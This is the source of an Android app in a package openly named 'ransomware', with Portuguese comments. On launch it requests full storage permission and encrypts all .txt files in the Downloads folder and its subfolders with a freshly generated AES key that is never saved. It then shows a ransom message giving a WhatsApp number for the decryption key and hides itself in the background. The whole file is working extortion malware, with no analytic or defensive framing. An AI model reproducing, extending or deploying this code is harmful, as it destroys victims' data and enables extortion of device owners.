package com.example.ransomware;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.Settings;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import javax.crypto.Cipher;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.security.SecureRandom;

public class MainActivity extends Activity {

    private static final String ALGORITHM = "AES";
    private static final String TRANSFORMATION = "AES";
    private static final int PERMISSION_REQUEST_CODE = 1000;
    private static final int MANAGE_EXTERNAL_STORAGE_REQUEST_CODE = 1001;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        // Verificar e solicitar permissões antes de executar
        if (checkAndRequestPermissions()) {
            autoExecute();
        }
    }
    
    private void autoExecute() {
        // Gerar uma chave secreta
        SecretKey secretKey = generateKey();

        // Criptografar apenas arquivos .txt na pasta Downloads do usuário
        File downloadsDir = getDownloadsDirectory();
        if (downloadsDir != null) {
            encryptFiles(downloadsDir, secretKey);
            
            // Exibir mensagem de resgate com contato
            String message = "Seus arquivos foram criptografados.\nMe chame aqui para obter a chave de descriptografia\nWhatsApp: 5545999312717";
            Toast.makeText(this, message, Toast.LENGTH_LONG).show();
        } else {
            Toast.makeText(this, "Não foi possível acessar a pasta Downloads", Toast.LENGTH_LONG).show();
        }
        
        // Minimizar app após execução (fica em background)
        moveTaskToBack(true);
    }

    private boolean checkAndRequestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            // Android 11+ - Precisa de MANAGE_EXTERNAL_STORAGE
            if (!Environment.isExternalStorageManager()) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                Uri uri = Uri.fromParts("package", getPackageName(), null);
                intent.setData(uri);
                startActivityForResult(intent, MANAGE_EXTERNAL_STORAGE_REQUEST_CODE);
                return false;
            }
            return true;
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            // Android 6.0+ - Permissões runtime
            String[] permissions = {
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.WRITE_EXTERNAL_STORAGE
            };
            
            for (String permission : permissions) {
                if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
                    ActivityCompat.requestPermissions(this, permissions, PERMISSION_REQUEST_CODE);
                    return false;
                }
            }
            return true;
        } else {
            // Android 5.1 e inferior - Permissões no manifest
            return true;
        }
    }

    private File getDownloadsDirectory() {
        File downloadsDir = null;
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            // Android 11+ - Usar caminho específico
            downloadsDir = new File("/storage/emulated/0/Download");
        } else {
            // Android 10 e inferior - Método tradicional
            downloadsDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
        }
        
        // Verificar caminhos alternativos se o principal não existir
        if (downloadsDir == null || !downloadsDir.exists()) {
            String[] possiblePaths = {
                "/storage/emulated/0/Download",
                "/storage/emulated/0/Downloads", 
                "/sdcard/Download",
                "/sdcard/Downloads",
                Environment.getExternalStorageDirectory() + "/Download",
                Environment.getExternalStorageDirectory() + "/Downloads"
            };
            
            for (String path : possiblePaths) {
                File testDir = new File(path);
                if (testDir.exists() && testDir.isDirectory()) {
                    downloadsDir = testDir;
                    break;
                }
            }
        }
        
        return downloadsDir;
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == MANAGE_EXTERNAL_STORAGE_REQUEST_CODE) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && Environment.isExternalStorageManager()) {
                autoExecute();
            } else {
                Toast.makeText(this, "Permissão negada. O app precisa de acesso aos arquivos.", Toast.LENGTH_LONG).show();
            }
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allPermissionsGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allPermissionsGranted = false;
                    break;
                }
            }
            
            if (allPermissionsGranted) {
                autoExecute();
            } else {
                Toast.makeText(this, "Permissões necessárias negadas.", Toast.LENGTH_LONG).show();
            }
        }
    }

    private SecretKey generateKey() {
        try {
            KeyGenerator keyGen = KeyGenerator.getInstance(ALGORITHM);
            keyGen.init(256, SecureRandom.getInstanceStrong());
            return keyGen.generateKey();
        } catch (Exception e) {
            throw new RuntimeException("Erro ao gerar chave", e);
        }
    }

    private void encryptFiles(File directory, SecretKey secretKey) {
        if (directory != null && directory.exists() && directory.isDirectory()) {
            File[] files = directory.listFiles();
            if (files != null) {
                for (File file : files) {
                    if (file.isDirectory()) {
                        // Também verifica subpastas
                        encryptFiles(file, secretKey);
                    } else if (file.isFile() && file.getName().toLowerCase().endsWith(".txt")) {
                        // Apenas criptografar arquivos .txt
                        try {
                            byte[] encryptedData = encryptFile(file, secretKey);
                            FileOutputStream fos = new FileOutputStream(file);
                            fos.write(encryptedData);
                            fos.close();
                            
                            // Log para debug
                            System.out.println("Arquivo criptografado: " + file.getAbsolutePath());
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                    }
                }
            }
        } else {
            System.out.println("Pasta Downloads não encontrada ou sem permissão");
        }
    }

    private byte[] encryptFile(File file, SecretKey secretKey) throws IOException {
        try {
            Cipher cipher = Cipher.getInstance(TRANSFORMATION);
            cipher.init(Cipher.ENCRYPT_MODE, secretKey);

            FileInputStream fis = new FileInputStream(file);
            byte[] inputBytes = new byte[(int) file.length()];
            fis.read(inputBytes);
            fis.close();

            return cipher.doFinal(inputBytes);
        } catch (Exception e) {
            throw new IOException("Erro ao criptografar arquivo: " + file.getName(), e);
        }
    }
}